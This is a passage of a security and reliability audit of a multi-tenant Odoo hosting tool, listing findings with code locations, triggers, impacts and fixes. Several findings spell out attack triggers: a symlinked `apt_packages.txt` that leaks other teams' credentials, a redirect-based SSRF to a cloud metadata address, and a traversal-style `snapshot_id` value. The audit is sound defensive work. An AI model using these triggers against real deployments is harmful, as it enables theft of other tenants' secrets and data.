  (`container.exec_run(["python3", "-c", script], ...)`), where an earlier,
  ordinary script of the same repository (or the tenant's own image) records
  the process arguments. Readable this way: `oduflow.toml` (every team's
  `auth_token`, `ui_password`, `production_token`, the S3 keys), other teams'
  secret and token stores, the cookie-signing secret. The `open` and the
  `exec_run` were verified by the lead. Fourth sink:
  `.oduflow/odoo.prod.conf` (`production_ops.py:444`). Spec 0013 (entry of
  2026-11-19) states that a tenant's files are never followed on the host.

- **Status:** Verified for `apt_packages.txt`. The `.oduflow/odoo.conf` sink
  is Reported.
- **Where:** `docker_ops/env_ops.py:1328-1355` (`_install_apt_packages`),
  reached from `:1476` and `:1849`, output returned via `:3376`. Second sink:
  `:3171-3178` → `_dev_base_conf_path` (`:5289-5293`) →
  `src/oduflow/extra_addons.py:2002`, `:2054`.
- **Trigger:** the team's repository (or the rw working tree) has
  `.oduflow/apt_packages.txt` as a symlink, for example to
  `../../../../../team_<other>/workspaces/<env>/env_credentials.json` or to
  `oduflow.toml`. Then `create_environment` or `pull_and_apply` runs.
- **Impact:** `os.path.isfile` and `open` follow the link on the host; every
  whitespace token of the target file is passed as an argument to `apt-get`
  inside the tenant's container (where the tenant is root) and comes back in
  the tool output (`[APT] Installed: ...` or apt's failure text). Readable
  this way: other teams' database passwords, git credential stores, MCP
  tokens, the server config. `.oduflow/odoo.conf` is the second sink: any INI
  file with an `[options]` section (another team's or a production's
  `odoo.conf`) is parsed on the host and copied into the tenant's
  `/etc/odoo`.
- **Evidence:**
  ```python
  apt_file = os.path.join(repo_path, ".oduflow", "apt_packages.txt")
  if not os.path.isfile(apt_file): ...
  with open(apt_file) as f:
      packages = [line.strip() for line in f if line.strip() and not line.startswith("#")]
  cmd = "apt-get install -y " + " ".join(packages)
  exit_code, output = container.exec_run(cmd, user="root")
  ```
- **Fix:** read tenant-controlled files from inside the container, or open
  with `O_NOFOLLOW` and require a regular file whose real path stays under
  the repository. Validate apt package names against a strict pattern. Audit
  every other host-side read of a path under a tenant repository
  (`sanitizer.py`, manifests, `.oduflow/*`).

### ENV-03 · P1 · Environment database names over 63 bytes are truncated by PostgreSQL; creating one environment drops another's database

- **Addendum (three reviewers).** A second trigger needs no second
  environment: `cleanup_orphans` reads the truncated name from `pg_database`
  and compares it with the untruncated `get_db_name(branch)`
  (`system_ops.py:7066`), so one long-named live environment is listed as an
  orphan and dropped when the cleanup is confirmed (`:7184-7190`). Template
  database names (`oduflow_template_<team>_<name>`, `naming.py:482-487`) have
  the same length problem. The PostgreSQL version matters: up to 16 (the
  default image is `postgres:16`) the startup packet truncates an over-long
  database name, so such an environment runs normally; from 17 on it fails to
  connect instead. A fourth reviewer argues that `_db_exists` compares the
  untruncated literal, so the second create would fail at `CREATE DATABASE`
  and drop nothing. That is the point to settle by running it.

- **Status:** Needs confirmation (rests on PostgreSQL truncating both the
  `DROP DATABASE` identifier and the `datname='...'` literal to 63 bytes; not
  executed).
- **Where:** `docker_ops/env_ops.py:2917-2939` (guard), `:1956-1960` (drop);
  `src/oduflow/naming.py:281-289` (the slug is cut to 63, then prefixed);
  `docker_ops/system_ops.py:2475` (`_db_exists`).
- **Trigger:** two environment names whose slugs are equal in their first
  `54 - len(team_id)` characters, for example a 53-character branch name and
  the same name plus `-v2` (names up to 100 characters are accepted).
- **Impact:** the Python strings differ, so the collision guard and the locks
  do not see a conflict; `_db_exists` matches the first environment's database
  and `DROP DATABASE ... WITH (FORCE)` drops it while it is running. The
  truncated role name collides the same way.
- **Fix:** bound the identifier the way `_bounded_pg_identifier` does for
  service databases, or reject names whose `get_db_name` exceeds 63 bytes.

### ENV-04 · P2 · Failures between workspace creation and container start are not rolled back

- **Where:** `docker_ops/env_ops.py:3038-3240`; rollback exists only at
  `:3297-3305`, `:3310-3320`, `:3340-3346`.
- **Trigger:** clone timeout or missing branch (`:3053`), missing extra repo
  (`:3102`), `reassign_db_ownership` refusing (`:3151`), malformed
  `.oduflow/odoo.conf` (`:3172`), `_mount_filestore` failing (`:3198`), no
  free port (`:3224`).
- **Impact:** the workspace and clone, a template-sized database, its role,
  a live fuse mount and the port reservation stay behind. `list_environments`
  does not show them (there is no container), the database counts against the
  quota, and it clears only on a same-name retry or manual `cleanup_orphans`.
- **Fix:** one `try` from the first `makedirs` to the end of setup that calls
  `_rollback_partial_environment`.

### ENV-05 · P2 · A template without a `filestore/` directory yields an environment with no filestore mount

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/env_ops.py:694-702`; compare `:3208-3219`.
- **Impact:** for a hand-placed template (`docs/templates.md:5`, `:53`),
  `_mount_filestore` returns without adding a volume and logs at debug level.
  The filestore is not persisted on the host; `update_environment` removes
  the container with `v=True`, so attachments are lost.
- **Fix:** create and bind the workspace `filestore` directory exactly as the
  no-template branch does.

### ENV-06 · P2 · The pre-create cleanup runs before the request's own refusals

- **Where:** `docker_ops/env_ops.py:2960` versus `:2971-2977`, `:2993`,
  `:3053`.
- **Trigger:** an environment whose container is gone but whose database and
  workspace remain; a `create_environment` for that name that is then refused
  (dangling `secret:` reference, `local_path` not allowed, branch missing).
- **Impact:** the database, role and filestore are destroyed and nothing is
  created. The comments at `:2941-2944` and `:2990-2992` state the opposite
  intent.
- **Fix:** move the cleanup after all input validation, ideally after the
  clone succeeds.

### ENV-07 · P3 · Rollback drops the role before the database, so the role always survives

- **Where:** `docker_ops/env_ops.py:1950-1963`;
  `docker_ops/system_ops.py:1697-1711`.
- **Impact:** `DROP ROLE` fails because the role still owns the database; the
  error is swallowed. One LOGIN role `u_<team>_<slug>` is left on every
  rolled-back create.
- **Fix:** drop the database first, then the role (as `delete_environment`
  does at `:4458-4475`), and log a failed role drop.

### ENV-08 · P3 · `remount_template_overlays` swallows a failed container restart

- **Where:** `docker_ops/env_ops.py:1023-1029` (`except APIError: pass`).
- **Impact:** after a template save, import or refresh, an environment that
  fails to start stays stopped and `remount_failures` is empty.
- **Fix:** append the failure to `result.failures`.

### ENV-09 · P3 · A failed apt or pip dependency install is reported as a successful create

- **Where:** `docker_ops/env_ops.py:1848-1850`; rendered at `server.py:1392`.
- **Impact:** the exit code is discarded; the tool answers "Environment
  provisioned successfully!" with `[PIP] install FAILED` buried in the setup
  log. `pull_and_apply` treats the same failure as an error (`:5355`).
- **Fix:** propagate the exit code or render an explicit warning first.

## Templates and system — `src/oduflow/docker_ops/system_ops.py` lines 3874–end

Unless an item says otherwise, status is **Reported**.

### SYS-01 · P1 · Publishing an environment under a new template name re-parents it onto that template while its label still names the old one

- **Status:** Verified (the remount onto the new template); the label claim
  (written once at `env_ops.py:3001`) is Reported.
- **Where:** `docker_ops/system_ops.py:5658-5677` (also `:5586`,
  `:5598-5605`, `:5625-5632`, `:7287-7295`); label read for every remount at
  `docker_ops/env_ops.py:4916` and `:7027`.
- **Trigger:** environment E was created from template A in overlay mode. A
  team user calls `save_as_template` for E with a new name B (the default MCP
  path and the only dashboard path).
- **Impact:** E's `upper`/`work` are wiped and E is mounted on B's filestore,
  but its label stays `oduflow.template=A`.
  1. Any later remount (host reboot, Oduflow restart, a re-baseline of A)
     mounts E on A's lower with the emptied upper: every attachment E wrote
     since it was created disappears from E, while its database still
     references them.
  2. `delete_template("B")` and `rename_template("B")` do not see E as a
     dependent and remove or move the lower layer E is mounted on.
- **Fix:** stop, unmount, wipe and remount the source only when
  `source_template == template_name`. When publishing under a different name,
  leave the source on its own template with its upper intact, or recreate its
  container with the new label in the same operation.

### SYS-02 · P1 · Nested template names: a phantom parent template is listed, and deleting it removes every child template's files

- **Status:** Verified.
- **Where:** `docker_ops/system_ops.py:7558-7585`, `:7287-7322`, `:7421`;
  `src/oduflow/settings.py:312-320` (`list_templates` returns only top-level
  directories); `src/oduflow/naming.py:482-487`.
- **Trigger:** a template with `/` in its name, for example `customer/base`
  (supported and tested). Then `list_templates`, followed by
  `delete_template("customer")` or `rename_template("customer", ...)`.
- **Impact:** `customer` is listed as a template and `customer/base` is not.
  `delete_template("customer")` passes the dependents guard (labels say
  `customer/base`), finds no database, and removes `templates/customer`,
  which holds the dump and filestore of every child. Also
  `get_template_db_name` maps `a/b` and `a-b` to the same database, so
  `delete_template("a-b")` drops the database of `a/b`.
- **Fix:** make `list_templates` walk to the directories that are templates;
  make delete and rename refuse a name whose directory contains other
  templates; make the template database name injective.

### SYS-03 · P1 · HTTP template import follows redirects past the SSRF guard and returns the response body to the caller

- **Status:** Verified (same mechanism as SRV-03).
- **Where:** `docker_ops/system_ops.py:6360` (`assert_allowed_url` on the
  original URL only), `:6374-6382`, `:6412-6455`.
- **Trigger:** a team user calls `import_template` with a URL they control,
  which answers `302 Location: http://169.254.169.254/...`.
- **Impact:** the redirected request reaches loopback and link-local
  addresses, and the first 2000 bytes of a non-zip response are returned in
  the error. `resp.read()` at `:6382` is also unbounded.
- **Fix:** an opener that does not follow redirects (or re-validates every
  hop), connect to the address that was validated, cap the read, log the
  unexpected body server-side instead of returning it.
- **Addendum (second reviewer, Reported).** Passing `db_name` skips the
  preliminary request, so a single redirecting response is enough; the
  `ExternalCommandError` that carries the response excerpt reaches the
  caller verbatim. The same `urlopen` pattern is in SRV-03; give both one
  shared no-redirect opener.

### SYS-04 · P1 · A failed template load leaves a partial database under the template's name, and environment creation will clone it

- **Addendum (raised from P2; a second reviewer reported it independently as
  P1).** The previous, working template database is dropped
  (`system_ops.py:4707-4714`) before the new load starts; `metadata.json`
  survives from the earlier load, so `template_is_ready` (`:5502-5514`) stays
  true; nothing checks `datistemplate`. `template_import.py:873-880` confirms
  that a partial database is an expected leftover. A nightly template sync
  that fails midway (truncated dump, disk full, SYS-15) therefore makes every
  environment created afterwards a clone of partial data, with no warning.

- **Where:** `docker_ops/system_ops.py:4707-4715`, `:4795-4813`,
  `:4836-4839`, `:4866-4870`; HTTP import `:6362-6363`, `:6471`,
  `:6534-6538`; consumer `docker_ops/env_ops.py:484-491`.
- **Impact:** the previous template database was already dropped; the
  half-restored one stays under the template's name. `create_environment`
  checks only that the database exists, so new environments are cloned from
  partial data without an error.
- **Fix:** restore into a temporary name and rename over the template after
  verification, or drop on every failure path; make environment creation
  require `datistemplate=true`.

### SYS-05 · P2 · Publish: files the source environment writes between the snapshot and its stop are deleted

- **Where:** `docker_ops/system_ops.py:5608-5612`, `:5622-5641`,
  `:5662-5666`.
- **Impact:** the snapshot is taken while the container runs; the container
  is stopped later, then its `upper` is wiped. Attachments written in the
  window exist in neither the template nor the environment.
- **Fix:** stop the source before the snapshot, or run a second incremental
  sync after the stop.

### SYS-06 · P2 · Publish reports success without a filestore when the source mount is stale

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/system_ops.py:5577-5579`, `:5608-5618`.
- **Impact:** `os.path.isdir` is False on a stale fuse mount (ENOTCONN), the
  filestore step is skipped with a warning, and the caller gets
  `"status": "promoted"` for a template that pairs the new database with the
  old filestore.
- **Fix:** use `overlay_mount_state` as `env_ops` does; remount before the
  snapshot; raise when the filestore cannot be read.

### SYS-07 · P2 · A template filestore is deleted before its replacement is in place

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/system_ops.py:5434-5450`, `:5683-5687`,
  `:6892-6894`.
- **Impact:** if the process dies during the `rmtree`, or the rename and the
  fallback copy fail, the template's lower layer is gone and the `finally`
  deletes the snapshot that held the only complete copy.
- **Fix:** the pattern already used in `attach_filestore` (`:6010-6024`):
  move the old directory aside, install the new one, restore on failure.

### SYS-08 · P2 · `list_templates` recreates the `metadata.json` that marks a failed re-publish as not ready

- **Where:** `docker_ops/system_ops.py:7565-7585` against `:5384-5394` and
  `:5509`; `:115-143`.
- **Impact:** a read path writes a sizes-only `metadata.json`, so
  `template_is_ready` becomes true for a template that mixes two snapshots;
  a managed `prod-<name>` template then fails its provenance check until it
  is deleted by hand.
- **Fix:** do not write metadata from a read path; use an explicit not-ready
  marker.

### SYS-09 · P2 · Production workloads are not started after a failed enable, and are started unintentionally whenever production PostgreSQL was found stopped

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/system_ops.py:4203-4220`, `:4133-4154`,
  `:4626-4629`.
- **Impact:** (a) if `ensure_prod_infra` raises after starting PostgreSQL
  (S3 unreachable), the next start sees PostgreSQL running and never starts
  the productions; (b) if PostgreSQL was stopped for any other reason, every
  production is started, including ones stopped on purpose.
- **Fix:** persist the disabled-to-enabled transition and the per-production
  intended state.

### SYS-10 · P2 · `destroy_system` removes kept databases of soft-deleted productions and all service databases

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/system_ops.py:6107-6136`, `:6170-6183`,
  `:6203-6216`.
- **Impact:** the guard looks only at registry records and production
  containers. A soft-deleted production has neither, but its database is kept
  in the production cluster; destroy then removes that cluster's container
  and volume. Service databases go the same way.
- **Fix:** extend the guard to tombstoned workspaces and service-database
  records; require an explicit purge flag.

### SYS-11 · P2 · `init_template --force` deletes the existing dump and filestore before the build can fail

- **Where:** `docker_ops/system_ops.py:4942-4948`, `:5053-5055`.
- **Impact:** operator CLI only. A failed build leaves the template without
  either; the filestore is the live lower layer of running overlay
  environments and is removed without unmounting them or checking dependents.
- **Fix:** build into temporary paths and swap at the end inside
  `remount_template_overlays`.

### SYS-12 · P2 · Tenant bridges get an unconditional `INPUT ... ACCEPT` rule on the host

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/system_ops.py:4544-4566`, called for each team
  network at `:4322`.
- **Impact:** on a host with a default-deny INPUT chain, code in a team's
  containers can reach every service bound on the host through the bridge
  gateway. `docs/security.md:614-616` documents the rule only for the shared
  bridge.
- **Fix:** limit the rule to the ports containers need, or do not add it for
  team networks.

### SYS-13 · P2 · `cleanup_orphans` honours `.protected` only for the workspace directory

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/system_ops.py:7078-7080` against `:7060-7069`,
  `:7095-7099`, `:7119-7126`.
- **Impact:** for a protected environment whose container is absent, the
  workspace is kept but its database, role and port reservation are removed.
- **Fix:** add protected workspace names to the set that databases, roles and
  ports are matched against.

### SYS-14 · P3 · `init_template` uses one fixed build database and container name for all teams and templates

- **Where:** `docker_ops/system_ops.py:4950-4957`, `:4979-4983`,
  `:4967-4969`.
- **Impact:** two concurrent `oduflow init-template` runs drop each other's
  build database; one can dump the other's data into its own template.
- **Fix:** derive both names from team and template, or take a system lock.

## Production backups — `backup_ops.py`, `backup_scheduler.py`, `walg.py`, `wal_monitor.py`, `s3_client.py`, `chunkstore/`

All files in this area were read in full. Unless an item says otherwise,
status is **Reported**. Several items rest on PostgreSQL, WAL-G or S3
behaviour that was not executed; these are marked **Needs confirmation**.

### BAK-01 · P0 · Prune deletes the filestore revision of every snapshot whose manifest it failed to read or cache

- **Status:** Verified. Found independently by two reviewers.
- **Where:** `src/oduflow/backup_ops.py:337-346` (tolerant refresh),
  `:1031-1061` (keep-set); `src/oduflow/chunkstore/prune.py:181-186`,
  `:196-202`, `:241-243`. Entry points: the weekly scheduler job
  (`backup_scheduler.py:329`) and `prune_production_backups`
  (`server.py:6819-6837`).
- **Trigger:** during a prune, any of: (1) the local manifest cache cannot be
  written (team at its disk quota, disk full); (2) one manifest GET fails
  (the body read at `s3_client.py:88-91` is outside botocore's retry); (3)
  one manifest is not valid JSON.
- **Impact:** the manifest is silently dropped from the list. Its S3 manifest
  and dump stay and the snapshot is still listed, but its filestore revision
  is missing from `keep_revisions`, so the chunkstore deletes the revision
  object in the same run. `restore_production` then fails on that snapshot.
  With trigger (1) every manifest of every production is dropped and every
  revision except the newest is deleted for the whole team. Prune reports
  success.
- **Evidence:**
  ```python
  # backup_ops.py:337-343
  for key in storage.list("manifests/"):
      try:
          manifest = json.loads(storage.get(key).decode("utf-8"))
          _cache_manifest(team, name, manifest)
          seen.add(f"{manifest['id']}.json")
      except Exception:
          logger.warning("Unreadable manifest %s", key)
  # backup_ops.py:1031, 1061
  manifests = list_snapshots(settings, team, name, refresh=True)
  keep_revisions[name] = revisions
  # chunkstore/prune.py:185-186, 241-242
  keep_set = set(keep_revisions[snapshot_id])
  keep_set.add(revisions[-1])
  for snapshot_id, revision in prune_targets:
      storage.delete(revision_key(snapshot_id, revision))
  ```
- **Fix:** give prune its own strict S3 listing that does not depend on the
  local cache and aborts the production's (or team's) prune if any object
  under `manifests/` cannot be fetched and parsed. Never call
  `chunkstore.prune` with a keep-set built from a partial listing. The
  chunkstore already applies "never delete blindly" to unreadable revision
  metadata (`prune.py:157-166`).

### BAK-02 · P1 · The filestore backup silently omits unreadable directories and reports a complete snapshot

- **Status:** Verified (`os.walk` has no `onerror`; `lstat` failures are
  skipped). The deterministic non-root scenario is Reported.
- **Where:** `src/oduflow/chunkstore/backup.py:308-316`, `:321-327`;
  `src/oduflow/backup_ops.py:624-626`, `:639-640`, `:238`, `:269-270`.
- **Trigger:** any directory in the production filestore that the server
  process cannot list. Deterministic case: a server running as non-root
  (documented in `docs/installation.md:34-38`) after one snapshot
  `restore_production`: the staged directory comes from `tempfile.mkdtemp`
  (mode 0700), is chowned to the Odoo uid and renamed into place; nothing
  re-applies the 0777 that `create_production` sets
  (`production_ops.py:1911-1912`).
- **Impact:** the tree walks as empty, the manifest says `files: 0` and the
  snapshot is reported completed. Every later snapshot has an empty
  filestore; restoring one swaps an empty directory into the live production
  and reports `healthy: True`. A missing filestore directory is recorded as
  revision 0, which restore treats as "exact empty filestore".
- **Fix:** pass an `onerror` that raises; fail on `lstat`/`readlink` errors
  other than ENOENT; give the staged restore directory the mode
  `create_production` uses; refuse or flag a snapshot whose file count drops
  to zero against the previous revision.

### BAK-03 · P1 · A targeted PITR leaves `recovery_target_time` behind; a later no-target restore inherits it

- **Status:** Needs confirmation (PostgreSQL and WAL-G behaviour).
- **Where:** `src/oduflow/walg.py:977-992`, `:1065-1066`.
- **Trigger:** one cluster restore with a target time T1, then at least one
  base backup, then a later cluster restore with no target (the
  disaster-recovery path).
- **Impact:** the latest base backup's `postgresql.auto.conf` still holds
  `recovery_target_time = 'T1'`; only `restore_command` is appended. Either
  PostgreSQL stops with "requested recovery stop point is before consistent
  recovery point" after PGDATA was already displaced, or recovery stops at
  the first commit and promotes, while the tool reports
  `target_time: "latest"`.
- **Fix:** after promotion, `ALTER SYSTEM RESET` the recovery settings before
  archiving resumes; always write an explicit `recovery_target_time` in the
  helper script; write the parsed timestamp, not the raw string.

### BAK-04 · P1 · Failed or stalled scheduled backups are not flagged anywhere an operator looks

- **Status:** Reported (high for the missing signal, medium for the hang).
- **Where:** `src/oduflow/backup_scheduler.py:231-241`, `:294-299`,
  `:339-341`, `:472-478`; `src/oduflow/health.py:73-83`, `:101-113`;
  `templates/dashboard.html:11034-11037`; `src/oduflow/backup_ops.py:130-134`
  (the pg_dump exec stream has no deadline); `src/oduflow/walg.py:694-699`
  (`backup-push` runs without the `timeout` wrapper).
- **Impact:** a failed snapshot, base backup or prune is written only to the
  registry or to `backup_scheduler.json` plus a WARNING log line. `/healthz`
  stays 200, the dashboard shows only the last successful snapshot id. A
  blocked job (pg_dump waiting on a lock) stops every later snapshot, base
  backup and prune for all teams, because the scheduler is one thread.
  Backups can be missing for weeks without a red signal.
- **Fix:** health checks for snapshot age, base-backup age, last prune result
  and a scheduler heartbeat; show `last_error` in the dashboard; bound
  pg_dump (`--lock-wait-timeout` plus a deadline) and `backup-push`.

### BAK-05 · P2 · After a PITR no base backup is requested, and base selection ignores timelines

- **Status:** Needs confirmation (PostgreSQL timeline semantics).
- **Where:** `src/oduflow/walg.py:844-845`, `:853-870`;
  `src/oduflow/backup_ops.py:1143-1153`.
- **Impact:** a second cluster restore before the next base backup can select
  a base on the abandoned timeline; PostgreSQL refuses it after PGDATA was
  displaced, and the cluster is down.
- **Fix:** call `backup_scheduler.request_base_backup(settings)` after a
  successful PITR; select the base by timeline ancestry.

### BAK-06 · P2 · Chunk fossils are never deleted once any production stops producing revisions

- **Where:** `src/oduflow/chunkstore/prune.py:146-150`, `:187-193`,
  `:226-235`, `:275-280`; `docker_ops/production_ops.py:2727-2767`.
- **Impact:** after a production is deleted or its schedule is set to `off`,
  no fossil collection ever becomes deletable; fossilized chunks accumulate
  for the whole team forever. The deleted production's manifests, dumps and
  revisions also stay in S3 with no tool to remove them.
- **Fix:** record in `last_revisions` only ids the caller still tracks; write
  the collection before renaming; give `delete_production` an option to purge
  backups.

### BAK-07 · P2 · Pre-deploy snapshots run without the team's backup-store lock

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/server.py:6510-6514` (only `@with_prod_lock`);
  `docker_ops/production_ops.py:3240-3242`;
  `src/oduflow/backup_ops.py:1166-1169`; the contrary claim in the comment at
  `server.py:6632-6634`.
- **Impact:** a prune overlapping a deploy can fossilize a chunk the in-flight
  snapshot just skipped uploading; the pre-deploy snapshot then cannot be
  restored until a later sweep resurrects it, or ever.
- **Fix:** take `prod_backups_lock_key(team)` around the hook in
  `_run_pre_update_hooks`.

### BAK-08 · P2 · Failed snapshots leave full database dumps in S3 that nothing reclaims

- **Where:** `src/oduflow/backup_ops.py:174-176`, `:228-230`, `:254`,
  `:1046-1054`.
- **Impact:** a failure after the dump upload leaves `db/{id}.pgdump` with no
  manifest; prune walks manifest ids only, so it stays forever (up to three
  per production per day with retries). The docstring says prune reclaims it.
- **Fix:** in prune, delete manifest-less dumps older than a grace period;
  delete the dump on the failure path; abort stale multipart uploads.

### BAK-09 · P2 · A failing `delete retain` makes the scheduler take up to three base backups a day

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/backup_scheduler.py:287-296`.
- **Impact:** `last_success_at` is set only after retention succeeds, so with
  credentials that cannot delete, the slot stays due and full base backups
  accumulate.
- **Fix:** record the base backup's success before running retention.

### BAK-10 · P2 · `restore_production` uses an unvalidated `snapshot_id` as a filesystem path

- **Where:** `src/oduflow/backup_ops.py:361-368`, `:624-626`, `:650`;
  `src/oduflow/server.py:6752`; `src/oduflow/web_ui.py:7485`, `:7511`.
- **Impact:** `snapshot_id="../../../<other-team>/.../<id>"` makes
  `_load_manifest` load another team's manifest, whose `db.key` is trusted
  (all teams share one bucket). Today this stops only because
  `tempfile.mkdtemp` fails on a prefix containing `/`, which is an accident,
  not a check.
- **Fix:** accept only `^\d{8}T\d{6}Z$`; require the manifest's team and
  production to match and `db.key` to be under this production's prefix.

### BAK-11 · P2 · Snapshot restore stages the filestore without a free-space check

- **Where:** `src/oduflow/backup_ops.py:602-611`, `:633-636` (compare
  `:814-832`).
- **Impact:** a restore of a filestore larger than the free space writes
  until ENOSPC; on a single-disk host this trips the WAL disk latch and stops
  every team's production and PostgreSQL.
- **Fix:** require free space of at least `manifest["filestore"]["bytes"]`
  plus the monitor's margin before staging.

### BAK-12 · P2 · Cluster PITR reports every stopped production as restarted

- **Where:** `src/oduflow/backup_ops.py:1119-1129`, `:1153-1160`;
  `src/oduflow/server.py:8166-8171`.
- **Impact:** a production that fails to start after the PITR is only logged;
  the result's `restarted` lists all of them. (Related: PRIOR-08.)
- **Fix:** return separate `restarted`, `failed` and `unhealthy` lists.

### BAK-13 · P2 · WAL recovery gives PostgreSQL 30 seconds, then the next monitor tick stops it again

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/wal_monitor.py:752-753`, `:765-778`, `:583-584`,
  `:487-492`.
- **Impact:** if crash recovery after a disk-full stop needs more than 30 s,
  `_wait_pg_ready` raises before `recovering=True` is saved, and the next
  tick stops PostgreSQL mid-recovery; `oduflow wal recover` can never
  succeed and all productions stay down.
- **Fix:** persist `recovering=True` before starting PostgreSQL and wait far
  longer while disk checks continue.

### BAK-14 · P2 · The PITR base-backup fetch is capped at 30 minutes and the helper is killed mid-fetch

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/walg.py:809`, `:986-990`, `:1015-1025`.
- **Impact:** for a cluster whose `backup-fetch` takes longer (roughly above
  100–200 GB) the restore can never complete, and each attempt leaves a
  partial `.pitr-stage-*` copy inside PGDATA.
- **Fix:** a configurable or size-proportional deadline; on timeout stop the
  helper gracefully and remove the stage directory.

### BAK-15 · P3 · A committed restore is reported as failed if the final `DROP DATABASE` errors

- **Where:** `src/oduflow/backup_ops.py:544-555`, `:693-707`.
- **Fix:** treat the final drop as best-effort so the commit point decides
  the result.

### BAK-16 · P3 · The public `/healthz` returns the raw S3 client error

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/s3_client.py:58-64`; `src/oduflow/health.py:80-83`;
  `src/oduflow/web_ui.py:7584-7588`.
- **Impact:** an unauthenticated caller learns the S3 endpoint URL and, with
  path-style addressing, the bucket name.
- **Fix:** map the exception to a fixed set of public details, as
  `walg._storage_error_detail` does.
- **Addendum (second reviewer).** The other checks do the same with their
  own exception text: `src/oduflow/health.py:44-45`, `:53-54`, `:66-67`,
  `:415`. Apply the fixed-details mapping to every check, not only S3. See
  STK-04 for the availability side of the same endpoint.

### BAK-17 · P3 · PITR leftovers and PostgreSQL logs accumulate inside the data volume

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/walg.py:994-998`;
  `templates/postgresql.conf:59-63`; `src/oduflow/prod_tune.py:143-146`.
- **Impact:** `.pitr-old-<ts>/` (a full copy of the old cluster) sits inside
  PGDATA, so every later base backup uploads it; PostgreSQL's daily log files
  are never truncated or pruned on the filesystem the disk guard protects.
- **Fix:** keep displaced directories beside PGDATA or exclude them from base
  backups; use a cyclic log filename with `log_truncate_on_rotation = on`.

### BAK-18 · P3 · `S3Storage.exists` treats HTTP 403 as "absent", so `ensure_config` can mint new store keys

- **Status:** Needs confirmation (low confidence; needs a store that ignores
  `If-None-Match`).
- **Where:** `src/oduflow/s3_client.py:78-86`, `:121-132`;
  `src/oduflow/chunkstore/format.py:94-115`.
- **Impact:** a transient 403 on the HEAD of `config` could overwrite the
  store config with fresh keys, making every existing revision unrestorable.
- **Fix:** treat only 404 as absent; refuse to create a config when the store
  already holds `snapshots/` or `chunks/` objects.

## Environments — `src/oduflow/docker_ops/env_ops.py` lines 3521–end (update, rename, switch, pull, recreate)

Unless an item says otherwise, status is **Reported**. The reviewer's
unvalidated extra-addons name finding is recorded as GIT-01, and its naming
findings are folded into SRV-08 and ENV-03.

### ENV-10 · P1 · `update_environment` checks public-hostname availability only after the container is removed and the rename is applied

- **Status:** Verified (container removal at `:6966`, state relocation at
  `:6981`, the check at `:7076`).
- **Where:** `docker_ops/env_ops.py:7075-7076`, `:6966`, `:6977-6991`,
  `:6479-6555` (`check_rename_target`), `:6902-6922`;
  `src/oduflow/naming.py:378-381`, `:433-443`.
- **Trigger:** Traefik routing, any of:
  1. rename (`switch_branch(..., new_name=...)` or `rename_to`) to
     `feature_x` while the same team has `feature-x`: container, workspace
     and database names differ, so `check_rename_target` passes, but both
     names give the DNS label `feature-x`;
  2. in a base-domain team whose dashboard is `dev.example.com`, rename to
     `dev`, or to any name whose label a service, production or static route
     already serves;
  3. `update_environment(hostname="shop")` when another team sharing the
     parent domain, or a production, serves `shop.<zone>`.
- **Impact:** `ConflictError` is raised after the old container is gone. In
  the rename cases the workspace, database and registries have already moved
  to the new name. `update_environment` and `start_environment` then report
  "does not exist", and `create_environment` under the new name hits the same
  conflict. Once the conflict is cleared, `create_environment` runs
  `_cleanup_old_environment`, which drops the leftover database and
  workspace, so the data is recoverable only by hand. The docstring
  (`:6732-6734`) promises "Conflicts are rejected before stopping the current
  container".
- **Fix:** compute the final environment name and route hostname first and
  call `_assert_env_hostname_available` (excluding the current environment)
  before `container.stop()`; add the same check to `check_rename_target`.

### ENV-11 · P1 · A new environment created under a renamed environment's old name takes over its PostgreSQL role

- **Status:** Verified (the role name is derived from the environment name;
  the password is always re-synced; a rename leaves the role untouched).
- **Where:** `docker_ops/env_ops.py:6610-6690`, `:3139-3142`, `:2917-2939`;
  `src/oduflow/env_credentials.py:15-18`;
  `docker_ops/system_ops.py:1651-1664`.
- **Trigger:** `switch_branch(env_name="task-1", ..., new_name="task-2")`.
  The role stays `u_<team>_task-1`, now recorded in
  `workspaces/task-2/env_credentials.json`. Later someone creates an
  environment named `task-1` again (the default name is the branch name).
- **Impact:**
  1. Create derives the same role name and `_create_pg_role` resets its
     password. The renamed environment keeps the old password, so its new
     database connections fail until `update_environment` runs on it, which
     resets the password back and breaks the other environment.
  2. One role now owns both databases. `restrict_database_access` revokes
     PUBLIC, so the owner role is the only isolation between environments:
     code in either container can open the other database. A scoped-token
     holder can do this through `run_odoo_shell` or `run_odoo_command`, which
     breaks per-environment confinement.
  3. Deleting either environment cannot drop the role.
- **Fix:** in create and in `check_rename_target`, refuse or pick another
  role name when the derived role is already recorded by a different
  workspace (`env_credentials.recorded_roles` is the ready primitive); or
  `ALTER ROLE ... RENAME` plus a credentials rewrite during relocation.

### ENV-12 · P2 · `recreate_environment` destroys the environment before it knows the replacement can be built

- **Where:** `docker_ops/env_ops.py:4578-4601` (pre-checks: disk, secrets,
  system readiness only), `:4615-4641`; failing steps inside create at
  `:2193-2198`, `:3101-3102`, `:2774-2792`. Related: PRIOR-02.
- **Impact:** if the branch was merged and deleted on origin, the git host or
  an extra-addons remote is unreachable, the token expired, an extra repo or
  branch in the label no longer resolves, or a concurrent create takes the
  released slot, then the container, database, filestore, workspace and agent
  checkout are deleted and `create_environment` raises. The share link and
  scoped token that recreate exists to preserve are revoked in the `except`
  block. The user asked for a rebuild and got a deletion.
- **Fix:** before `delete_environment`, verify the branch with
  `git ls-remote` under the team credentials, resolve every extra-addons
  checkout with `ensure_shared_checkout`, and keep the slot and hostname
  reservation across the delete.

### ENV-13 · P2 · `recreate_environment` does not replay stack labels, auto-install modules or the stack sanitize setting

- **Where:** `docker_ops/env_ops.py:4617-4632`; consumers `:3012-3017`,
  `src/oduflow/stack_ops.py:161-162`, `:595-600`, `:625`,
  `src/oduflow/template_generations.py:439`.
- **Impact:** the new container has no `oduflow.stack*` labels, so the next
